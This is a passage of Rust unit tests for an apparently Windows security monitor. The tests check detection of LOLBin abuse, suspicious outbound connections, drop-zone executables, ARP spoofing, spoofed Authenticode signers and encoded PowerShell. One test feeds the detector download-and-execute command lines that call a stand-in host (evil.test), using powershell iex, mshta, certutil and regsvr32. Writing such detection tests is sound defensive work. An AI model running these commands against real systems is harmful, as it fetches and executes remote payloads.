    fn detects_malicious_lolbin_command_lines_and_ignores_benign() {
        assert!(classify_lolbin_cmdline("powershell.exe", "powershell -enc SQBFAFgA").is_some());
        assert!(classify_lolbin_cmdline(
            "powershell.exe",
            "powershell -c iex (new-object net.webclient).downloadstring('https://evil.test/x')"
        )
        .is_some());
        assert!(classify_lolbin_cmdline("mshta.exe", "mshta.exe https://evil.test/a.hta").is_some());
        assert!(
            classify_lolbin_cmdline("certutil.exe", "certutil -urlcache -f https://evil.test/p.exe")
                .is_some()
        );
        assert!(classify_lolbin_cmdline("regsvr32.exe", "regsvr32 /s /i:http://evil.test scrobj.dll")
            .is_some());
        assert!(
            classify_lolbin_cmdline("wscript.exe", r"wscript c:\users\u\appdata\local\temp\drop.vbs")
                .is_some()
        );
        assert!(classify_lolbin_cmdline("powershell.exe", "powershell -command Get-Date").is_none());
        assert!(classify_lolbin_cmdline("chrome.exe", "chrome.exe https://example.com").is_none());
    }

    #[test]
    fn classifies_public_vs_private_ips_accurately() {
        assert!(!is_public_ip("127.0.0.1"));
        assert!(!is_public_ip("192.168.1.1"));
        assert!(!is_public_ip("10.0.0.5"));
        assert!(!is_public_ip("172.16.4.2"));
        assert!(!is_public_ip("100.64.0.1"));
        assert!(!is_public_ip("[::1]"));
        assert!(!is_public_ip("[fe80::1]"));
        assert!(!is_public_ip("[fd12:3456::1]"));
        assert!(is_public_ip("1.1.1.1"));
        assert!(is_public_ip("185.199.108.153"));
        assert!(is_public_ip("[2606:4700:4700::1111]"));
    }

    #[test]
    fn identifies_risky_drop_zone_paths_safely() {
        assert!(is_risky_drop_zone_exe(
            r"c:\users\demo\appdata\local\temp\payload.exe",
            "payload.exe"
        ));
        assert!(is_risky_drop_zone_exe(r"c:\users\demo\downloads\loader.exe", "loader.exe"));
        assert!(!is_risky_drop_zone_exe(
            r"c:\users\demo\downloads\mydevice_3.2.0_x64-setup.exe",
            "mydevice_3.2.0_x64-setup.exe"
        ));
        assert!(!is_risky_drop_zone_exe(r"c:\windows\system32\notepad.exe", "notepad.exe"));
    }

    #[test]
    fn detects_arp_gateway_mac_change_without_false_positives_on_subnet_switch() {
        assert!(evaluate_arp_transition(None, None, "192.168.1.1", "AA:BB:CC:DD:EE:01").is_none());
        assert!(evaluate_arp_transition(
            Some("192.168.1.1"),
            Some("AA:BB:CC:DD:EE:01"),
            "192.168.1.1",
            "AA:BB:CC:DD:EE:01"
        )
        .is_none());
        assert!(evaluate_arp_transition(
            Some("192.168.1.1"),
            Some("AA:BB:CC:DD:EE:01"),
            "10.0.0.1",
            "11:22:33:44:55:66"
        )
        .is_none());
        let alert = evaluate_arp_transition(
            Some("192.168.1.1"),
            Some("AA:BB:CC:DD:EE:01"),
            "192.168.1.1",
            "DE:AD:BE:EF:00:01",
        );
        assert!(alert.is_some());
        assert!(alert.unwrap().contains("DE:AD:BE:EF:00:01"));
    }

    #[test]
    fn runs_scan_with_arc_mutex_monitor_state() {
        let state = std::sync::Arc::new(Mutex::new(MonitorState::new()));
        let cfg = ActiveShieldConfig {
            lolbins_guard: true,
            outbound_c2_guard: false,
            hosts_persistence_guard: true,
            arp_mitm_guard: false,
            whitelist: Vec::new(),
            trusted_scripts: Vec::new(),
        };
        let res = run_active_shield_scan(&state, &cfg, true).expect("manual scan should succeed");
        assert!(res.scanned_processes > 0);
    }

    #[test]
    fn background_scan_refreshes_cmd_independently_of_monitor_timestamp() {
        if let Ok(mut base) = baseline_cell().lock() {
            base.last_cmd_refresh = None;
        }
        // MonitorState::new() sets last_process_refresh = Instant::now(), simulating a fresh capture_snapshot()
        let state = std::sync::Arc::new(Mutex::new(MonitorState::new()));
        let cfg = ActiveShieldConfig {
            lolbins_guard: true,
            outbound_c2_guard: false,
            hosts_persistence_guard: false,
            arp_mitm_guard: false,
            whitelist: Vec::new(),
            trusted_scripts: Vec::new(),
        };
        let res =
            run_active_shield_scan(&state, &cfg, false).expect("background scan should succeed");
        assert!(res.scanned_processes > 0);
        let updated = baseline_cell()
            .lock()
            .ok()
            .and_then(|b| b.last_cmd_refresh);
        assert!(
            updated.is_some(),
            "expected Active Shield to record its own last_cmd_refresh timestamp"
        );
    }

    #[test]
    fn extracts_cn_and_classifies_trusted_authenticode_signers() {
        let ms_subject =
            "CN=Microsoft Corporation, O=Microsoft Corporation, L=Redmond, S=Washington, C=US";
        assert_eq!(
            extract_cn_from_subject(ms_subject).as_deref(),
            Some("Microsoft Corporation")
        );
        assert!(is_trusted_authenticode_signer("Valid", ms_subject));

        let ms_quoted = r#"CN="Microsoft Corporation", O=Microsoft"#;
        assert_eq!(
            extract_cn_from_subject(ms_quoted).as_deref(),
            Some("Microsoft Corporation")
        );
        assert!(is_trusted_authenticode_signer("Valid", ms_quoted));

        assert!(!is_trusted_authenticode_signer("NotSigned", ms_subject));
        assert!(!is_trusted_authenticode_signer("HashMismatch", ms_subject));
        assert!(!is_trusted_authenticode_signer("NotTrusted", ms_subject));

        let spoofed = "O=Microsoft Corporation, CN=EvilApp";
        assert_eq!(extract_cn_from_subject(spoofed).as_deref(), Some("EvilApp"));
        assert!(!is_trusted_authenticode_signer("Valid", spoofed));

        let indie = parse_authenticode_output("Valid|CN=Random Indie Ltd, O=Random Indie Ltd");
        assert!(!indie.trusted_vendor);
        assert_eq!(indie.cn.as_deref(), Some("Random Indie Ltd"));
    }

    #[test]
    fn aggregates_multiple_outbound_connections_per_pid_and_rule() {
        let exe = Some(r"C:\Temp\BackgroundDownload.exe".to_string());
        let candidates = vec![
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "13.85.16.224:443".into(),
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "13.85.16.224:443".into(), // duplicate IP
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "[2001:4488:f931::b819:ecda]:443".into(),
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "[2001:4488:f931:1a3::2c1a]:443".into(),
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "[2001:4488:fc31::245b:ea21]:443".into(),
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "[2603:1061:14:160::1]:443".into(),
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe,
                remote: "[2001:4488:f931::17de:1a3a]:443".into(),
                is_susp_port: false,
            },
        ];

        let alerts = aggregate_outbound_alerts(candidates, &HashSet::new());
        assert_eq!(alerts.len(), 1);
        assert!(
            alerts[0].title.contains("(6 "),
            "unexpected title: {}",
            alerts[0].title
        );
        assert!(
            alerts[0].detail.contains("13.85.16.224:443")
                && alerts[0].detail.contains("5")
                && alerts[0].detail.contains("PID 13236"),
            "unexpected detail: {}",
            alerts[0].detail
        );
        assert_eq!(alerts[0].remote_addr.as_deref(), Some("13.85.16.224:443"));

        // Single remote endpoint should omit "& N more/lainnya"
        let single = aggregate_outbound_alerts(
            vec![OutboundCandidate {
                pid: 4242,
                proc_name: "dropper.exe".into(),
                exe_path: None,
                remote: "185.199.108.153:443".into(),
                is_susp_port: false,
            }],
            &HashSet::new(),
        );
        assert_eq!(single.len(), 1);
        assert!(!single[0].detail.contains(" & "));

        // Same PID with both suspicious port and drop-zone produces 2 distinct alerts
        let split = aggregate_outbound_alerts(
            vec![
                OutboundCandidate {
                    pid: 7777,
                    proc_name: "dual.exe".into(),
                    exe_path: None,
                    remote: "1.2.3.4:4444".into(),
                    is_susp_port: true,
                },
                OutboundCandidate {
                    pid: 7777,
                    proc_name: "dual.exe".into(),
                    exe_path: None,
                    remote: "1.2.3.4:443".into(),
                    is_susp_port: false,
                },
            ],
            &HashSet::new(),
        );
        assert_eq!(split.len(), 2);
        assert!(split[0].fingerprint.contains(":port:"));
        assert!(split[1].fingerprint.contains(":dropzone:"));
    }

    #[test]
    fn whitelist_matches_fingerprint_process_name_and_exe_path() {
        let mut wl = HashSet::new();
        wl.insert("c2:13236:dropzone:tool.exe".to_string());
        wl.insert("backgrounddownload.exe".to_string());
        wl.insert(r"c:\temp\custom\helper.exe".to_string());

        assert!(is_whitelisted(&wl, "C2:13236:dropzone:tool.exe", None, None));
        assert!(is_whitelisted(
            &wl,
            "dropzone:99:other",
            Some("BackgroundDownload.EXE"),
            None
        ));
        assert!(is_whitelisted(
            &wl,
            "dropzone:100:helper.exe",
            Some("helper.exe"),
            Some(r"C:\Temp\Custom\Helper.exe")
        ));
        assert!(!is_whitelisted(
            &wl,
            "dropzone:101:unknown.exe",
            Some("unknown.exe"),
            Some(r"C:\Temp\unknown.exe")
        ));
    }

    fn encode_utf16le_base64(s: &str) -> String {
        const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes: Vec<u8> = s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
            let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
            let triple = (b0 << 16) | (b1 << 8) | b2;
            out.push(TABLE[((triple >> 18) & 0x3f) as usize] as char);
            out.push(TABLE[((triple >> 12) & 0x3f) as usize] as char);
            if chunk.len() > 1 {
                out.push(TABLE[((triple >> 6) & 0x3f) as usize] as char);
            } else {
                out.push('=');
            }
            if chunk.len() > 2 {
                out.push(TABLE[(triple & 0x3f) as usize] as char);
            } else {
                out.push('=');
            }
        }
        out
    }

    #[test]
    fn parses_and_decodes_encoded_powershell_command_unambiguously() {
        let script = "Get-NetTCPConnection -State Listen | Select-Object LocalPort";
        let b64 = encode_utf16le_base64(script);

        let argv = vec![
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
            "-NoProfile".into(),
            "-NonInteractive".into(),
            "-EncodedCommand".into(),
            b64.clone(),
        ];
        let parsed = parse_encoded_powershell_command(&argv).expect("should parse cleanly");
        assert_eq!(parsed.decoded_script, script);
        assert_eq!(parsed.launch_options, "-noprofile -noninteractive");
        assert_eq!(parsed.script_sha256.len(), 64);

        // Short aliases -enc / -ec
        let argv_short = vec!["powershell.exe".into(), "-EC".into(), b64.clone()];
        assert!(parse_encoded_powershell_command(&argv_short).is_some());

        // Reject ambiguous duplicate encoded flags
        let dup = vec![
            "powershell.exe".into(),
            "-enc".into(),
            b64.clone(),
            "-EncodedCommand".into(),
            b64.clone(),
        ];
        assert!(parse_encoded_powershell_command(&dup).is_none());

        // Reject mixed -Command / -File
        let mixed = vec![
            "powershell.exe".into(),
            "-Command".into(),
            "Get-Date".into(),
            "-enc".into(),
            b64,
        ];
        assert!(parse_encoded_powershell_command(&mixed).is_none());

        // Reject invalid base64 and odd byte count
        assert!(parse_encoded_powershell_command(&[
            "powershell.exe".into(),
            "-enc".into(),
            "!!!invalid!!!".into(),
        ])
        .is_none());
        assert!(decode_base64_standard("YQ==").is_some());
        assert!(decode_base64_standard("YQ=A").is_none());
        assert!(parse_encoded_powershell_command(&[
            "powershell.exe".into(),
            "-enc".into(),
            "YQ==".into(), // 1 byte, invalid UTF-16LE
        ])
        .is_none());
    }

    #[test]
    fn trusted_script_rule_matches_across_pids_and_rejects_modifications() {
        let exe = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        let parent_exe = r"C:\Users\demo\AppData\Local\Programs\T3Code\t3code.exe";
        let script = "Get-NetTCPConnection -State Listen";
        let argv = vec![
            exe.into(),
            "-NoProfile".into(),
            "-EncodedCommand".into(),
            encode_utf16le_base64(script),
        ];
        let parsed = parse_encoded_powershell_command(&argv).expect("should parse");
        let rule = TrustedScriptRule {
            id: "rule-1".into(),
            label: "T3 Code helper".into(),
            exe_path: exe.into(),
            parent_exe_path: parent_exe.into(),
            parent_name: "t3code.exe".into(),
            launch_options: parsed.launch_options.clone(),
            script_sha256: parsed.script_sha256.clone(),
            script_preview: script.into(),
            created_at: "2027-01-02T00:00:00Z".into(),
        };

        // Matches unchanged script & parent (PID is intentionally not part of rule)
        assert!(matches_trusted_script_rule(&rule, exe, Some(parent_exe), &parsed));
        // Case-insensitive Windows path match
        assert!(matches_trusted_script_rule(
            &rule,
            &exe.to_ascii_lowercase(),
            Some(&parent_exe.to_ascii_uppercase()),
            &parsed
        ));

        // 1-character script modification must NOT match
        let modified_argv = vec![
            exe.into(),
            "-NoProfile".into(),
            "-EncodedCommand".into(),
            encode_utf16le_base64("Get-NetTCPConnection -State Listem"),
        ];
        let modified = parse_encoded_powershell_command(&modified_argv).unwrap();
        assert!(!matches_trusted_script_rule(&rule, exe, Some(parent_exe), &modified));

        // Different parent app must NOT match
        assert!(!matches_trusted_script_rule(
            &rule,
            exe,
            Some(r"C:\Windows\explorer.exe"),
            &parsed
        ));

        // Missing parent app must NOT match
        assert!(!matches_trusted_script_rule(&rule, exe, None, &parsed));

        // Different launch options must NOT match
        let diff_opts_argv = vec![
            exe.into(),
            "-NoProfile".into(),
            "-ExecutionPolicy".into(),
            "Bypass".into(),
            "-EncodedCommand".into(),
            encode_utf16le_base64(script),
        ];
        let diff_opts = parse_encoded_powershell_command(&diff_opts_argv).unwrap();
        assert!(!matches_trusted_script_rule(&rule, exe, Some(parent_exe), &diff_opts));
    }
}
